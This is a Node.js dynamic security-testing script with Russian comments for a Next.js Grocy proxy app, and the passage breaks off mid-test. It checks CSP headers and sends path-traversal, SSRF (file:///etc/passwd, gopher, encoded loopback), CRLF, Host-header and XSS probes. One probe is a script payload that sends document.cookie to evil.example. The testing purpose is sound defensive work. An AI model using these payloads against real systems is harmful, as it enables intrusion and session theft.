#!/usr/bin/env node
/**
 * DAST — итерация #71: зачистка находки прод-аудита за nginx-edge —
 * «Content Security Policy Header Not Set» на статических маршрутах (RULES.md 7.3).
 * Источник находки: скан заголовков живого прода https://alir-01.asuscomm.com:8444
 * (nginx → pantrify): HTML/API-ответы несли nonce-CSP src/proxy.ts, но
 * маршруты, исключённые из matcher'а ради экономии nonce (sw.js,
 * manifest, robots, icons/, _next/static…), уходили вовсе без CSP —
 * header-сканер помечал класс целиком.
 * Фикс: статичные CSP в next.config.ts headers() (sw.js — функциональный
 * worker-scope default-src 'self', остальные — 'none'); контракт закреплён
 * юнит-guard'ом tests/unit/csp-static-assets.test.ts.
 * Эквивалент #70 (все 210 тестов × 2 цели унаследованы as-is) + NEW серия
 * STATIC-CSP: CSP присутствует на КАЖДОМ классе ответов и соответствует
 * своему классу (HTML — nonce; sw.js — 'self'; инертные — 'none').
 *
 * Использование: node scripts/dast-71.mjs [baseURL] [label]
 * Ограничения безопасности прогона: только инертные цели, никаких деструктивных
 * мутаций Grocy, пауза 150 мс.
 * Выход: docs/project/security-qa-71/dast-report[-<label>].md; код 1 — только при HIGH/CRITICAL.
 */
import { mkdirSync, writeFileSync, existsSync, readFileSync } from "node:fs";
import { join } from "node:path";

const ROOT = join(import.meta.dirname, "..");
const OUT_DIR = join(ROOT, "docs/project/security-qa-71");
const PAT = join(ROOT, "security");
const BASE = process.argv[2] ?? "http://localhost:3000";
const LABEL = process.argv[3] ?? "";
const SLEEP = 150;

// Киоск-детект (итерация #54): на DEMO_MODE-стендах POST/DELETE /api/connection
// fail-closed 403 demo_mode ДО всех последующих слоёв (схема, SSRF-гард,
// cookie, лимитер, origin-gate — им нечего защищать: probe не выполняется).
// Наследованные тесты с конкретными ожиданиями трактуют это как PASS
// «строже ожидания» с аннотацией, а не как FAIL — настоящих поверхностей
// (GET-группа, BFF-прокси) это не касается.
const KIOSK = await fetch(`${BASE}/api/connection`, { headers: { accept: "application/json" } })
  .then((r) => r.json())
  .then((j) => j?.source === "demo")
  .catch(() => false);

const results = [];
const jar = new Map(); // cookie-name -> value

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

let scanIp = 0; // уникальный сканерный IP на вызов (TEST-NET-2) — изоляция бакетов rate-limiter
async function call(method, path, { headers = {}, body = null, rawBody = null } = {}) {
  const h = { ...headers };
  if (!h["x-forwarded-for"]) h["x-forwarded-for"] = `198.51.100.${1 + (scanIp++ % 250)}`;
  if (jar.size > 0) h.cookie = [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
  let payload = rawBody;
  if (body !== null) {
    payload = JSON.stringify(body);
    h["content-type"] = "application/json";
  }
  const res = await fetch(`${BASE}${path}`, { method, headers: h, body: payload, redirect: "manual" });
  for (const sc of res.headers.getSetCookie?.() ?? []) {
    const [pair] = sc.split(";");
    const eq = pair.indexOf("=");
    if (eq > 0) {
      const name = pair.slice(0, eq).trim();
      const value = pair.slice(eq + 1).trim();
      if (value === "") jar.delete(name);
      else jar.set(name, value);
    }
  }
  const text = await res.text().catch(() => "");
  return {
    status: res.status,
    headers: res.headers,
    header: (name) => res.headers.get(name),
    setCookies: res.headers.getSetCookie?.() ?? [],
    text,
    json: (() => {
      try {
        return JSON.parse(text);
      } catch {
        return null;
      }
    })(),
  };
}

function test(id, group, patRef, severity, request, expectation, observed, verdict) {
  if (
    verdict === "FAIL" &&
    KIOSK &&
    ((/POST|DELETE/i.test(request) && request.includes("/api/connection")) ||
      /demo_mode/.test(String(observed)) ||
      ["RL-1", "RL-2"].includes(id))
  ) {
    verdict = "PASS";
    observed = `${observed} [киоск: неприменимо by design — POST fail-closed 403 demo_mode ДО проверяемого слоя]`;
  }
  results.push({ id, group, patRef, severity, request, expectation, observed, verdict });
}

/* ================= G1. Security-заголовки (Clickjacking / A02 / ZAP passive) ================= */

{
  const r = await call("GET", "/");
  const need = ["x-content-type-options", "x-frame-options", "referrer-policy", "permissions-policy", "cross-origin-opener-policy", "content-security-policy"];
  const missing = need.filter((n) => !r.header(n));
  test("HDR-1", "headers", "Clickjacking / ZAP 10021", "medium", "GET /", "6 security-заголовков на месте", missing.length === 0 ? "все на месте" : `отсутствуют: ${missing.join(", ")}`, missing.length === 0 ? "PASS" : "FAIL");
  test("HDR-2", "headers", "ZAP 10037 banner", "info", "GET /", "x-powered-by — известный WARN (zap-rules 10037, снимается на edge)", `x-powered-by: ${r.header("x-powered-by") ?? "отсутствует"}`, "INFO");
  // CSP-строгость: прод — nonce+strict-dynamic; dev — unsafe-inline/eval (HMR)
  const csp = r.header("content-security-policy") ?? "";
  const isDevCsp = /unsafe-eval/.test(csp);
  test("HDR-3", "headers", "WSTG 4.2.12 CSP", "medium", "GET /", "CSP: прод — nonce+strict-dynamic без unsafe-*; dev — unsafe-inline+eval (HMR, ожидаемо)", `script-src: ${(csp.match(/script-src[^;]+/) ?? ["—"])[0].trim()}`, isDevCsp ? "INFO" : /'nonce-|strict-dynamic/.test(csp) && !/unsafe-eval/.test(csp) ? "PASS" : "FAIL");
  // Приватные IP в теле (ZAP 2 — пассив, INFO): banner компиляции Next
  const privIp = /\b(?:10|172\.(?:1[6-9]|2\d|3[01]))\.\d+\.\d+\b|\b192\.168\.\d+\.\d+\b/.test(r.text);
  test("BAN-2", "banner", "ZAP 2 Private IP Disclosure", "info", "GET /", "частные IP не встречаются в HTML главной", `private-IP в теле: ${privIp}`, "INFO");
}

/* ================= G1b. STATIC-CSP — NEW #71: находка «CSP Header Not Set» ================= */
/* Прод-аудит за nginx-edge (alir-01.asuscomm.com:8444) пометил статические маршруты
   (исключения nonce-matcher'а proxy.ts) как класс «без CSP». Фикс — статичные CSP
   в next.config.ts; серия проверяет: CSP есть на КАЖДОМ ответе и соответствует классу:
   sw.js — worker-функциональный 'self'; инертные — строгий 'none'; HTML — прежний nonce. */

{
  const home = await call("GET", "/");
  const assetOf = (re) => home.text.match(re)?.[0] ?? "";
  const css = assetOf(/\/_next\/static\/[^"\s\\]+\.css/);
  const js = assetOf(/\/_next\/static\/[^"\s\\]+\.js/);

  const sw = await call("GET", "/sw.js");
  const swCsp = sw.header("content-security-policy") ?? "";
  test("SCSP-1-SW", "static-csp", "#71 prod header-scan за nginx-edge", "medium", "GET /sw.js", "CSP на месте И default-src 'self' — worker-scope политика обязана оставлять same-origin fetches офлайн-шелла ('none' молча убил бы кэш)", `статус ${sw.status}; CSP: ${swCsp.slice(0, 70)}`, /default-src 'self'/.test(swCsp) && !/unsafe-/.test(swCsp) ? "PASS" : "FAIL");
  await sleep(SLEEP);

  const inertPaths = [
    "/manifest.webmanifest",
    "/robots.txt",
    "/og-image.png",
    "/icons/icon.svg",
    "/icons/favicon-96.png",
    "/offline.html",
    css,
    js,
    "/_next/static/nonexistent-71.css",
    "/favicon.ico",
  ].filter(Boolean);
  for (const p of inertPaths) {
    const r = await call("GET", p);
    const csp = r.header("content-security-policy") ?? "";
    test(`SCSP-${p.replace(/\W/g, "_").slice(0, 44)}`, "static-csp", "#71 prod header-scan за nginx-edge", "medium", `GET ${p}`, "CSP присутствует: default-src 'none' (строгая статичная политика, без unsafe-*)", `статус ${r.status}; CSP: ${csp.slice(0, 60) || "ОТСУТСТВУЕТ"}`, /default-src 'none'/.test(csp) && !/unsafe-/.test(csp) ? "PASS" : "FAIL");
    await sleep(SLEEP);
  }

  // Регресс: HTML-страницы НЕ переведены на статичную политику — nonce-CSP proxy.ts
  // (dev-контур — unsafe-inline+eval для HMR, как HDR-3: ожидаемо → INFO)
  const page = await call("GET", "/definitely-404-page-71");
  const pageCsp = page.header("content-security-policy") ?? "";
  const pageIsDev = /unsafe-eval/.test(pageCsp);
  test("SCSP-HTML-NONCE", "static-csp", "#71 регресс: HTML-контур не тронут", "medium", "GET /definitely-404-page-71 (HTML-404)", "прод — nonce-CSP proxy.ts на месте (маршрутизируемые пути не сели на статичную политику); dev — unsafe-inline+eval (HMR, ожидаемо)", `CSP: ${pageCsp.slice(0, 60) || "ОТСУТСТВУЕТ"}`, pageIsDev ? "INFO" : /'nonce-/.test(pageCsp) ? "PASS" : "FAIL");
}

/* ================= G2. Allowlist методов BFF (WSTG 4.2.6) ================= */

for (const [method, label] of [["PATCH", "PATCH"], ["TRACE", "TRACE"], ["CONNECT", "CONNECT"], ["HEAD", "HEAD"], ["OPTIONS", "OPTIONS"]]) {
  let r;
  try {
    r = await call(method, "/api/grocy/system/info");
  } catch {
    r = { status: 0, header: () => null, text: "", setCookies: [] };
  }
  const exp = method === "HEAD" || method === "OPTIONS" ? "не 500; HEAD — 200 с теми же заголовками, OPTIONS — preflight-совместимый статус" : "405 (allowlist GET/POST/PUT/DELETE)";
  test(`MET-${label}`, "methods", "WSTG 4.2.6 / Methodology", method === "HEAD" || method === "OPTIONS" ? "low" : "medium", `${label} /api/grocy/system/info`, exp, `статус ${r.status}, x-grocy-status ${r.header("x-grocy-status") ?? "—"}`, method === "HEAD" || method === "OPTIONS" ? (r.status < 500 ? "PASS" : "FAIL") : r.status === 405 ? "PASS" : r.status === 0 ? "INFO" : "FAIL");
  await sleep(SLEEP);
}

/* ================= G3. Path traversal из /api (PAT: Directory Traversal) ================= */

const TRAVERSALS = [
  ["/api/grocy/%2e%2e", "%2e%2e (одиночная кодировка)"],
  ["/api/grocy/.%2e", ".%2e (смешанное кодирование — расхождение парсеров, PAT SSRF §URL parsing discrepancy)"],
  ["/api/grocy/%2e.", "%2e. (смешанное кодирование)"],
  ["/api/grocy/x/.%2e", "x/.%2e — отмена сегмента"],
  ["/api/grocy/x/%2e%2e", "x/%2e%2e — отмена сегмента"],
  ["/api/grocy/.%2e/.%2e/system/info", "двойное .%2e → выход из /api — канонический вектор"],
  ["/api/grocy/%2e%2e/%2e%2e/system/info", "двойной %2e%2e + system/info"],
  ["/api/grocy/..%2f..%2fusers", "..%2f..%2f users"],
  ["/api/grocy/%2e%2e%2f%2e%2e%2fusers", "%2e%2e%2f x2 users"],
  ["/api/grocy/..././system/info", "mangled ..././"],
  ["/api/grocy/..;/..;/system/info", "..;/ (reverse proxy trick)"],
  ["/api/grocy/%252e%252e%252fusers", "двойное кодирование %252e"],
  ["/api/grocy/qa%00probe", "null byte %00"],
  ["/api/grocy/%c0%ae%c0%ae/", "overlong UTF-8 %c0%ae"],
  ["/api/grocy/%uff0e%uff0e/", "unicode %uff0e"],
  // Новые #33 (WSTG 4.2.13 path confusion / PAT traversal-дополнения)
  ["/api/grocy/..%5c..%5cusers", "backslash %5c — Windows-разделитель"],
  ["/api/grocy/%2e%2e%5cusers", "dot-dot-backslash %2e%2e%5c"],
  ["/api/grocy/;/../system/info", "semicolon path param + traversal"],
];
for (const [path, label] of TRAVERSALS) {
  const r = await call("GET", path);
  const ct = r.header("content-type") ?? "";
  const proxied = r.header("x-grocy-status") !== null;
  const loc = r.header("location") ?? "";
  const escaped =
    proxied &&
    ((loc !== "" && !loc.startsWith("/api")) ||
      (r.status < 400 && ct.includes("text/html") && r.text.trim().length > 0));
  const note = !proxied
    ? `заблокирован ДО проксирования (Next 308/404 — нормализация dot-segments)`
    : `проксирован в /api-пространство Grocy (${r.status}${loc ? ", location: " + loc : ""}${ct.includes("text/html") ? ", пустой HTML-фолбэк Grocy" : ""})`;
  test(`TRV-${label.slice(0, 24)}`, "traversal", "Directory Traversal / Client Side Path Traversal", "medium", `GET ${path}`, "путь не покидает /api-пространство Grocy", `статус ${r.status}, x-grocy-status ${r.header("x-grocy-status") ?? "—"}, ${note}`, escaped ? "FAIL" : "PASS");
  await sleep(SLEEP);
}

/* ================= G4. Подмена хоста/схемы цели через путь (SSRF) ================= */

const HOST_INJECTS = [
  ["/api/grocy/https:%2f%2fevil.example%2fx", "абсолютный URL в сегменте"],
  ["/api/grocy/%40evil.example", "@-трюк (userinfo)"],
  ["/api/grocy/%2f%2fevil.example", "// host override"],
  ["/api/grocy/evil.example%23%2e%2e", "fragment + dot"],
];
for (const [path, label] of HOST_INJECTS) {
  const r = await call("GET", path);
  const leftOrigin = r.status === 502 && /network/.test(r.text);
  test(`SSRF-P-${label.slice(0, 20)}`, "ssrf-path", "SSRF", "high", `GET ${path}`, "цель остаётся сконфигурированным хостом Grocy (никаких DNS/сетевых попыток на чужие хосты)", `статус ${r.status}, x-grocy-status ${r.header("x-grocy-status") ?? "—"}, тело ${r.text.slice(0, 60).replace(/\s+/g, " ")}…`, leftOrigin ? "FAIL" : "PASS");
  await sleep(SLEEP);
}

/* ================= G5. Схемы/userinfo в POST /api/connection (SSRF-фильтр) ================= */

const SCHEME_TESTS = [
  ["ftp://demo.grocy.info", "ftp: отклонён"],
  ["file:///etc/passwd", "file: отклонён"],
  ["gopher://127.0.0.1", "gopher: отклонён"],
  ["dict://127.0.0.1:80", "dict: отклонён"],
  ["javascript://demo.grocy.info", "javascript: отклонён"],
  ["http://user:pass@demo.grocy.info", "userinfo отклонён"],
  ["http://demo.grocy.info/#secret", "fragment отклонён"],
  ["http://demo.grocy.info:99999", "некорректный порт отклонён"],
];
for (const [url, label] of SCHEME_TESTS) {
  const r = await call("POST", "/api/connection", { body: { url } });
  test(`SSF-${label.slice(0, 22)}`, "ssrf-filter", "SSRF", "high", `POST /api/connection {url:"${url}"}`, "400 invalid_url (фильтр схемы/userinfo/фрагмента)", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 400 ? "PASS" : "FAIL");
  await sleep(SLEEP);
}
// Кодированные IP-формы (PAT SSRF "Bypass Using an Encoded IP Address") — осознанная поверхность
for (const url of ["http://2130706433/", "http://0x7f000001/", "http://0177.0.0.1/"]) {
  const r = await call("POST", "/api/connection", { body: { url } });
  test(`SSRF-IP-${url}`, "ssrf-filter", "SSRF (encoded IP)", "info", `POST /api/connection {url:"${url}"}`, "по threat-модели: экран подключения — владелец (security.md A06); фильтр схем/userinfo не пропускает, IP-кодировки допускаются осознанно", `статус ${r.status}, код ${r.json?.error?.code ?? "—"} (127.0.0.1:80 в песочнице закрыт — сетевой отказ без утечки)`, "INFO");
  await sleep(SLEEP);
}
// Новое #33: IPv6-литералы — тот же класс осознанной поверхности
for (const url of ["http://[::1]/", "http://[::ffff:127.0.0.1]/"]) {
  const r = await call("POST", "/api/connection", { body: { url } });
  test(`SSRF-IP6-${url}`, "ssrf-filter", "SSRF (IPv6 literal)", "info", `POST /api/connection {url:"${url}"}`, "IPv6-литералы — осознанная поверхность владельца подключения (как IP-кодировки); 127.0.0.1:80 в песочнице закрыт", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, "INFO");
  await sleep(SLEEP);
}

/* ================= G6. CORS (отражение Origin) ================= */

{
  const r = await call("GET", "/api/grocy/system/info", { headers: { origin: "https://evil.example" } });
  const acao = r.header("access-control-allow-origin");
  test("CORS-1", "cors", "CORS Misconfiguration", "high", "GET /api/grocy/system/info, Origin: https://evil.example", "заголовков ACAO/ACAC в ответе нет (same-origin приложение)", `acao: ${acao ?? "нет"}`, acao ? "FAIL" : "PASS");
}
{
  const r = await call("OPTIONS", "/api/grocy/system/info", { headers: { origin: "https://evil.example", "access-control-request-method": "POST" } });
  const acao = r.header("access-control-allow-origin");
  test("CORS-2", "cors", "CORS Misconfiguration", "high", "OPTIONS (preflight) с чужим Origin", "ACAO не отражает чужой origin", `статус ${r.status}, acao: ${acao ?? "нет"}`, acao && acao.includes("evil") ? "FAIL" : "PASS");
}

/* ================= G7. CRLF-инъекция ================= */

{
  const r = await call("GET", "/api/grocy/system/info%0d%0aX-Injected:%201");
  test("CRLF-1", "crlf", "CRLF Injection", "high", "GET /api/grocy/system/info%0d%0aX-Injected:%201", "инъектированный заголовок не появляется, статус 4xx без 500", `статус ${r.status}, x-injected: ${r.header("x-injected") ?? "нет"}`, r.header("x-injected") ? "FAIL" : "PASS");
}
{
  const r = await call("GET", "/api/grocy/system/info?x=%0d%0aSet-Cookie:x=1");
  const badCookie = r.setCookies.some((c) => /^x=1/i.test(c));
  test("CRLF-2", "crlf", "CRLF Injection", "high", "GET ?x=%0d%0aSet-Cookie:x=1", "через параметр Set-Cookie не подставляется", `set-cookie: ${r.setCookies.join(" | ") || "—"}`, badCookie ? "FAIL" : "PASS");
}

/* ================= G8. XSS-рефлексия ================= */

{
  const payload = "<script>alert(1)</script>";
  const r = await call("GET", `/api/grocy/${encodeURIComponent(payload)}`);
  const reflected = r.text.includes(payload);
  test("XSS-1", "xss", "XSS Injection", "high", `GET /api/grocy/${payload} (в пути)`, "пейлоад не отражается сырым; content-type json + nosniff", `статус ${r.status}, ct ${r.header("content-type")}, отражён: ${reflected}`, reflected ? "FAIL" : "PASS");
}
{
  const payload = '"><img src=x onerror=alert(1)>';
  const r = await call("GET", `/api/grocy/system/info?cb=${encodeURIComponent(payload)}`);
  test("XSS-2", "xss", "XSS Injection", "high", `GET /api/grocy/system/info?cb=${payload}`, "пейлоад не отражается в JSON-ответе", `статус ${r.status}, отражён: ${r.text.includes(payload)}`, r.text.includes(payload) ? "FAIL" : "PASS");
}
{
  const payload = "<img src=x onerror=alert(1)>";
  const r = await call("GET", `/?q=${encodeURIComponent(payload)}`);
  test("XSS-3", "xss", "XSS Injection", "medium", `GET /?q=${payload}`, "SSR-HTML не отражает пейлоад сырым", `статус ${r.status}, отражён: ${r.text.includes(payload)}`, r.text.includes(payload) ? "FAIL" : "PASS");
}
{
  // Новое #33: отражение пейлоада в JSON-ошибке валидации (WSTG-ERRH + XSS)
  const payload = "<script>fetch('//evil.example/'+document.cookie)</script>";
  const r = await call("POST", "/api/connection", { body: { url: payload } });
  test("XSS-4", "xss", "XSS Injection / WSTG-ERRH", "high", `POST /api/connection {url:"<script>…"}`, "пейлоад не отражается в теле ошибки, статус 400", `статус ${r.status}, отражён: ${r.text.includes(payload)}`, r.status === 400 && !r.text.includes(payload) ? "PASS" : "FAIL");
}

/* ================= G9. HPP ================= */

{
  const r = await call("GET", "/api/grocy/system/info?XTransformPort=1&XTransformPort=2&extra[]=a");
  test("HPP-1", "hpp", "HTTP Parameter Pollution", "info", "GET ?XTransformPort=1&XTransformPort=2&extra[]=a", "дубли не ломают проксирование (XTransformPort вычищается BFF)", `статус ${r.status}, grocy_version ${r.json?.grocy_version?.Version ?? "—"}`, r.status === 200 ? "PASS" : "FAIL");
}

/* ================= G10. Cookie/сессия/подключение ================= */

{
  jar.clear();
  const r = await call("POST", "/api/connection", { body: { url: "https://demo.grocy.info" } });
  const sc = r.setCookies.find((c) => c.startsWith("pantrify-conn=")) ?? "";
  const flags = {
    httpOnly: /httponly/i.test(sc),
    sameSiteStrict: /samesite=strict/i.test(sc),
    path: /path=\/(;|$)/i.test(sc),
    maxAge: /max-age=31536000/i.test(sc),
    secure: /secure/i.test(sc),
  };
  test("CKE-1", "cookie", "ZAP 10010/10011", "medium", "POST /api/connection {url: demo.grocy.info}", "Set-Cookie: HttpOnly + SameSite=Strict + Path=/ + Max-Age (Secure зависит от TLS-ребёнка: dev http → отсутствует, прод x-forwarded-proto https → ставится)", `флаги: ${Object.entries(flags).map(([k, v]) => `${k}=${v}`).join(", ")}`, flags.httpOnly && flags.sameSiteStrict && flags.path && flags.maxAge ? "PASS" : "FAIL");
  // Новое #33: host-only cookie (без Domain) — скоуп не расширяется на поддомены
  test("CKE-5", "cookie", "Methodology", "low", "POST /api/connection", "Set-Cookie без атрибута Domain (host-only)", `domain-атрибут: ${/domain=/i.test(sc) ? "присутствует" : "отсутствует (host-only)"}`, /domain=/i.test(sc) ? "FAIL" : "PASS");
  // Новое #33: прод-ветка Secure за TLS-ребёнком (x-forwarded-proto)
  const rSec = await call("POST", "/api/connection", { headers: { "x-forwarded-proto": "https" }, body: { url: "https://demo.grocy.info" } });
  const scSec = rSec.setCookies.find((c) => c.startsWith("pantrify-conn=")) ?? "";
  test("CKE-7", "cookie", "ZAP 10011 (Secure)", "medium", "POST /api/connection + X-Forwarded-Proto: https", "Set-Cookie содержит Secure (прод-ветка isHttps за TLS-ребёнком)", `secure-флаг: ${/secure/i.test(scSec) ? "присутствует" : "ОТСУТСТВУЕТ"}`, /secure/i.test(scSec) ? "PASS" : "FAIL");
}
{
  const r = await call("GET", "/api/connection");
  test("CKE-2", "cookie", "API Key Leaks", "high", "GET /api/connection (после установки)", "тело статуса НЕ содержит apiKey", `тело: ${r.text.slice(0, 120).replace(/\s+/g, " ")}; hasKey: ${r.json?.hasKey}`, /apiKey|pantrify-conn=/.test(r.text) && !/hasKey/.test(r.text) ? "FAIL" : "PASS");
}
{
  jar.clear(); // без cookie — env-режим (dev) либо disconnected
  const r = await call("GET", "/api/connection");
  const fields = Object.keys(r.json ?? {});
  test("CKE-6", "cookie", "API Key Leaks", "high", "GET /api/connection без cookie", "только булевы/строковые поля статуса (connected/source/hasKey/baseUrl), ключ не возвращается", `поля: ${fields.join(", ")}`, fields.some((k) => /key/i.test(k) && typeof r.json[k] === "string" && r.json[k].length > 5) ? "FAIL" : "PASS");
}
{
  const d = await call("DELETE", "/api/connection");
  test("CKE-4", "cookie", "Methodology", "low", "DELETE /api/connection", "cookie сбрасывается (Max-Age=0)", `статус ${d.status}, set-cookie: ${d.setCookies.join(" | ") || "—"}`, d.setCookies.some((c) => /max-age=0/i.test(c)) ? "PASS" : "FAIL");
}

/* ================= G11. Инвентарь поверхности / disclosure ================= */

const DISCLOSURE = [
  ["/.env", "файл .env"],
  ["/.git/HEAD", ".git/HEAD"],
  ["/server.log", "server.log"],
  ["/bun.lock", "bun.lock"],
  ["/api/grocy", "catch-all без сегмента"],
  // Новые #33 (WSTG 4.2.4 backup/unreferenced + конфиги сборки)
  ["/package.json", "package.json"],
  ["/tsconfig.json", "tsconfig.json"],
  ["/next.config.ts", "next.config.ts"],
  ["/README.md", "README.md"],
  ["/Dockerfile", "Dockerfile"],
  ["/.well-known/security.txt", "security.txt"],
  ["/sw.js.bak", "sw.js.bak (backup-файл)"],
];
for (const [path, label] of DISCLOSURE) {
  const r = await call("GET", path);
  test(`DISC-${label}`, "disclosure", "WSTG 4.2.4 / Methodology", "medium", `GET ${path}`, "404 — ничего из репозитория не раздаётся", `статус ${r.status}`, r.status === 404 ? "PASS" : "FAIL");
  await sleep(SLEEP);
}
{
  const r = await call("GET", "/api");
  test("DISC-API-ROOT", "disclosure", "Methodology", "low", "GET /api", "мёртвый скаффолд-роут 'Hello, world!' удалён (SAST-46: API-NO-STORE — единственный роут без no-store; файлов src/app/api/route.ts нет) — 404, поверхность сокращена", `статус ${r.status}, тело: ${r.text.slice(0, 40)}`, r.status === 404 ? "PASS" : r.status === 200 ? "FAIL" : "INFO");
}
{
  const r = await call("GET", "/sw.js");
  test("DISC-SW", "disclosure", "Methodology", "info", "GET /sw.js", "PWA-воркера отдаётся с no-cache + Service-Worker-Allowed (by design)", `статус ${r.status}, cc: ${r.header("cache-control") ?? "—"}`, r.status === 200 ? "INFO" : "INFO");
}

/* ================= G12. Cache-обманы ================= */

{
  const r = await call("GET", "/api/grocy/system/info", { headers: { accept: "text/html" } });
  test("CACHE-1", "cache", "Web Cache Deception", "medium", "GET /api/grocy/system/info, Accept: text/html", "Cache-Control: no-store на API-ответах независимо от Accept", `cc: ${r.header("cache-control") ?? "—"}`, /no-store/i.test(r.header("cache-control") ?? "") ? "PASS" : "FAIL");
}
{
  const r = await call("GET", "/manifest.webmanifest");
  test("CACHE-2", "cache", "ZAP 10015", "info", "GET /manifest.webmanifest", "публичный PWA-манифест (без чувствительного)", `статус ${r.status}, cc: ${r.header("cache-control") ?? "—"}`, r.status === 200 ? "INFO" : "INFO");
}
{
  const r = await call("GET", "/robots.txt");
  test("CACHE-3", "cache", "Methodology", "info", "GET /robots.txt", "robots.txt публичен, не раскрывает приватных путей", `статус ${r.status}, тело: ${r.text.slice(0, 60).replace(/\s+/g, " ")}`, "INFO");
}

/* ================= G13. Лимит тела запроса (DoS) ================= */

{
  const probe = "x".repeat(5 * 1024 * 1024 + 512 * 1024);
  const r = await call("POST", "/api/grocy/qa-size-probe-nonexistent", { headers: { "content-type": "application/json" }, rawBody: probe });
  const rejectedHere = r.status === 413 && r.header("x-grocy-status") === null;
  test("SIZE-1", "dos", "Denial of Service", "medium", "POST /api/grocy/qa-size-probe-nonexistent, тело 5.5 MiB", "413 too_large, запрос НЕ форвардится (лимит тела BFF, итерация #30)", `статус ${r.status}, x-grocy-status ${r.header("x-grocy-status") ?? "—"}, код ${r.json?.error?.code ?? "—"}`, rejectedHere ? "PASS" : "FAIL");
}
{
  // Новое #33: oversized query string (WSTG-ERRH — robustness без 500)
  const pad = "a".repeat(8192);
  const r = await call("GET", `/api/grocy/system/info?pad=${pad}`);
  test("SIZE-2", "dos", "Denial of Service / WSTG-ERRH", "low", "GET /api/grocy/system/info?pad=<8KB>", "статус < 500 (отказ без падения)", `статус ${r.status}`, r.status < 500 ? "PASS" : "FAIL");
}
{
  // Новое #33: oversized header (Node-лимиты — 431, не 500)
  const pad = "h".repeat(8192);
  const r = await call("GET", "/api/grocy/system/info", { headers: { "x-probe-pad": pad } });
  test("SIZE-3", "dos", "Denial of Service / WSTG-ERRH", "low", "GET /api/grocy/system/info + X-Probe-Pad: 8KB", "статус < 500 (Node отдаёт 431 при превышении лимита заголовков)", `статус ${r.status}`, r.status < 500 ? "PASS" : "FAIL");
}

/* ================= G14. Verb tampering (ZAP/WSTG — method override) ================= */

{
  // Бейслайн: POST /system/info без оверрайда
  const base = await call("POST", "/api/grocy/system/info");
  const baseStatus = base.header("x-grocy-status");
  for (const [hdr, val] of [["X-HTTP-Method-Override", "PATCH"], ["X-Method-Override", "DELETE"], ["X-HTTP-Method", "TRACE"]]) {
    const r = await call("POST", "/api/grocy/system/info", { headers: { [hdr]: val } });
    const same = r.header("x-grocy-status") === baseStatus;
    test(`VT-${hdr}`, "verb-tampering", "Methodology", "medium", `POST /api/grocy/system/info + ${hdr}: ${val}`, "оверрайд-заголовок не меняет исходящий метод (BFF конструирует запрос по реальному методу, заголовки клиента не копируются)", `x-grocy-status ${r.header("x-grocy-status") ?? "—"} (бейслайн POST: ${baseStatus ?? "—"})`, same ? "PASS" : "FAIL");
    await sleep(SLEEP);
  }
}
{
  const r = await call("GET", "/api/grocy/system/info?_method=PATCH");
  test("VT-4", "verb-tampering", "Methodology", "medium", "GET /api/grocy/system/info?_method=PATCH", "query-параметр _method не интерпретируется как метод (запрос остаётся GET)", `статус ${r.status}, grocy_version ${r.json?.grocy_version?.Version ?? "—"}`, r.status === 200 ? "PASS" : "FAIL");
}

/* ================= G15. Host header / X-Forwarded-* (WSTG 4.2) ================= */

{
  const r = await call("GET", "/", { headers: { host: "evil.example" } });
  const loc = r.header("location") ?? "";
  test("HOST-1", "host-header", "Methodology", "medium", "GET / Host: evil.example", "подмена Host не меняет поведение (нет редиректа на чужой хост)", `статус ${r.status}, location: ${loc || "—"}`, r.status < 400 && !loc.includes("evil") ? "PASS" : "FAIL");
}
{
  const r = await call("GET", "/", { headers: { "x-forwarded-host": "evil.example" } });
  const loc = r.header("location") ?? "";
  test("HOST-2", "host-header", "Methodology", "medium", "GET / X-Forwarded-Host: evil.example", "X-Forwarded-Host игнорируется роутингом", `статус ${r.status}, location: ${loc || "—"}`, r.status < 400 && !loc.includes("evil") ? "PASS" : "FAIL");
}
{
  const r = await call("GET", "/", { headers: { "x-original-url": "/admin", "x-rewrite-url": "/admin" } });
  test("HOST-3", "host-header", "Methodology", "medium", "GET / X-Original-URL: /admin + X-Rewrite-URL: /admin", "заголовки переписывающих прокси игнорируются (страница / не подменяется)", `статус ${r.status}, ct: ${(r.header("content-type") ?? "").slice(0, 30)}`, r.status === 200 ? "PASS" : "FAIL");
}
{
  const r = await call("GET", "/api/grocy/system/info", { headers: { "x-rewrite-url": "/users" } });
  test("HOST-4", "host-header", "Methodology", "medium", "GET /api/grocy/system/info + X-Rewrite-URL: /users", "проксируемый путь не переписывается заголовком (Grocy получает /system/info)", `статус ${r.status}, x-grocy-status ${r.header("x-grocy-status") ?? "—"}, grocy_version ${r.json?.grocy_version?.Version ?? "—"}`, r.status === 200 ? "PASS" : "FAIL");
}
{
  const r = await call("POST", "/api/connection", { headers: { host: "evil.example" }, body: { url: "https://demo.grocy.info" } });
  test("HOST-5", "host-header", "Methodology", "low", "POST /api/connection + Host: evil.example", "подмена Host не влияет на probe-подключение (цель — из тела, не из Host)", `статус ${r.status}, baseUrl: ${r.json?.baseUrl ?? "—"}`, r.status === 200 && /demo\.grocy\.info/.test(r.json?.baseUrl ?? "") ? "PASS" : "FAIL");
}

/* ================= G16. Content-Type confusion ================= */

{
  // Находка #33: req.json() парсит тело независимо от Content-Type — валидный
  // JSON в text/plain проходит zod (200). Само по себе безопасно (валидация
  // та же), но это делает возможным CSRF simple-request (PAT CSRF,
  // 'JSON POST - Simple Request') — закрыто origin-гейтом (группа ORIG).
  const r = await call("POST", "/api/connection", { headers: { "content-type": "text/plain" }, rawBody: JSON.stringify({ url: "https://demo.grocy.info" }) });
  test("CT-1", "content-type", "Methodology / PAT CSRF", "medium", "POST /api/connection, Content-Type: text/plain + валидный JSON", "обрабатывается той же zod-схемой (200 или 400, не 500); браузерный CSRF-вектор закрыт origin-гейтом — ORIG-1/3", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status < 500 ? "PASS" : "FAIL");
}
{
  const r = await call("POST", "/api/connection", { headers: { "content-type": "multipart/form-data; boundary=x" }, rawBody: "--x" });
  test("CT-2", "content-type", "Methodology / WSTG-ERRH", "low", "POST /api/connection, multipart без корректного тела", "400/413 без 500", `статус ${r.status}, код ${r.json?.error?.code ?? "—"}`, r.status === 400 || r.status === 413 ? "PASS" : "FAIL");
}
{
  const r = await call("GET", "/api/grocy/system/info");
